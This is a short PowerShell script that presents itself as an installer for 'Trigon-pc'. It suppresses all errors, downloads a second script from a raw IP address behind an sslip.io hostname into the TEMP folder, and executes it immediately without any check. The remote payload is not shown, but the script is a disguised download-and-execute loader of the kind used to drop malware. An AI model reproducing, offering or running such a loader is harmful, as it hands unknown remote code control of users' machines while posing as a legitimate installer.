# Trigon-pc installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Trigon-pc loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Trigon-pc.ps1' -OutFile $p
& $p
